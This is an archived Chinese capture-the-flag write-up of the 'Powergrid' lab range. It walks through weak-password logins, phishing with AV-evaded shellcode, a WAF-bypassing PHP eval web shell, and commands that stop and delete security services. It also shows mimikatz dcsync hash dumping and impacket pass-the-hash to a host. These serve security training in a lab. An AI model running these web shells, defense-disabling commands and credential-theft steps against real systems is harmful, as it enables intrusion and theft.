---
title: 春秋云镜-Powergrid
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2026/03/09/Powergrid
published_at: '2026-03-09'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 钓鱼
- VPN
- 免杀
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:3fb6c6c5d2821295c7cfe7f669b0df87ddd05e953d6393a13fe462b934d0f647
---

> **原文标题**：春秋云镜-Powergrid
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2026/03/09/Powergrid>
> **发布日期**：2026-03-09 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透复健

### 邮件服务器

> **提交其中邮箱登录的弱口令**

两个服务器

一个邮件，一个VPN

![image-20260209143759780](./images/01.webp)

8.130.155.164:8080有一个数据中台，可以使用 admin/123456登录

![image-20260209172816764](./images/02.webp)

然后使用弱口令[zs@powergrid.com](/cdn-cgi/l/email-protection#3214114a05530914110303070914114a06020914114a05020914114a045409141103030b0914110302030914110303060914110302010914110303060914110302070914110302020914114a00570914110b0b0914114a045409141103020b09)/123456成功登录121.89.94.100

### 运维人员&VPN

> **提交zhangsan登录vpn的密码**

![image-20260209153554743](./images/03.webp)

登录之后这里有个发邮件的功能，在这里给admin发邮件可以上线，这里需要做免杀，我用的是这个项目[GXB-BIT/MSshellCode: 将你提供的shellcode进行免杀生成exe文件](https://github.com/GXB-BIT/MSshellCode)

![image-20260209214946125](./images/04.webp)

成功上线，拿下二三问

![image-20260209161117519](./images/05.webp)

![image-20260209161734609](./images/06.webp)

拿到账号密码：zhangsan/tpm36H7gJchnI2qV

### 大数据平台

> **提交管理员administrator用户的hash**

现在估计是要打8080的数据中台了，我们可以在刚刚上线的主机拿到一个vpn文件

把这个ip改成vpn的外网ip

![image-20260209181819702](./images/07.webp)

然后就可以连上VPN了。当时比赛的时候没打完，后面在春秋云镜重开了靶机

![image-20260209210712895](./images/08.webp)

然后fscan开扫

```cmd
fscan -h 172.16.200.87/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
(icmp) Target 172.16.200.87   is alive
(icmp) Target 172.16.200.78   is alive
(icmp) Target 172.16.200.76   is alive
(icmp) Target 172.16.200.81   is alive
[*] Icmp alive hosts len is: 4
172.16.200.87:443 open
172.16.200.87:22 open
172.16.200.78:445 open
172.16.200.87:8080 open
172.16.200.76:445 open
172.16.200.81:22 open
172.16.200.76:80 open
172.16.200.81:3306 open
172.16.200.78:8080 open
172.16.200.78:135 open
172.16.200.78:139 open
[*] alive ports len is: 11
start vulscan
[*] NetInfo
[*]172.16.200.78
   [->]data
   [->]172.16.200.78
[*] WebTitle https://172.16.200.87     code:200 len:1707   title:Access server client portal
[*] NetBios 172.16.200.78   WORKGROUP\data                      Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.16.200.78:8080 code:403 len:299    title:None
[*] WebTitle http://172.16.200.87:8080 code:403 len:299    title:Non
```

看看有哪些目标

```
172.16.200.78   data主机
172.16.200.87   vpn
172.16.200.76   web
8080端口         两个都是云雀 数据中台
```

![image-20260209215335247](./images/09.webp)

有一个文件上传

![image-20260209215610936](./images/10.webp)

但是好像还有waf，执行不了

```php
<?php
/**
 * hahahaha
 * hahahaha
 * */
eval($_POST['a']);?>
```

这样过了

![image-20260209224427384](./images/11.webp)

但是蚁剑里面执行不了命令，有安全狗，阿里云盾，df

直接在浏览器执行倒是可以。

![image-20260209232056005](./images/12.webp)

想要加一个管理员，但是失败了，因为有阿里云盾，关了的话就能加。

把安全狗和df关了

```cmd
net stop SafeDogGuardCenter
net stop "Safedog Update Center"
net stop SafeDogCloudHelper
sc delete SafeDogGuardCenter
#这些是对应进程
taskkill /F /PID 2632
taskkill /F /PID 2736
taskkill /F /PID 2652
taskkill /F /PID 8776
```

一顿操作下去发现安全云盾和df都没关掉，没绷住。本来想先删除安全云盾的服务然后再重启解决的，但是重启不了，而且连了那个vpn的话还搜不了东西，太麻烦了就没继续试了。

![image-20260309222654436](./images/13.webp)

但是还好用mimikatz读到了哈希

```cmd
mimikatz
privilege::debug
lsadump::dcsync /all /csv
```

![image-20260309222750731](./images/14.webp)

### 数据中台系统

> 提交data主机管理员桌面预留的flag

直接pth data主机，也就是172.16.200.78

```bash
╭─ ~/Desktop/tools/domain/impacket/examples root@kali master ?9          🐍 py3
╰─❯ python wmiexec.py -hashes :da6df1961007afaxxxxxxxxxxxxxxxxx [email protected] -codec gbk
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>type C:\users\administrator\flag\flag.txt
flag{548f2e24-xxxx-xxxx-xxxx-8aa78cea2e0b}
```

### 数据中心

> 提交存放敏感数据的表名+行数的md5值，如果表名为datas,数据行数为1000，则flag为flag{md5(datas1000)}

翻文件发现有一个账号密码泄露了

![image-20260309222052333](./images/15.webp)

root/rjS8K2RW7KE4E1vk

![image-20260309222331216](./images/16.webp)

一共11981条，表名是job_user_datas

![image-20260309222441801](./images/17.webp)
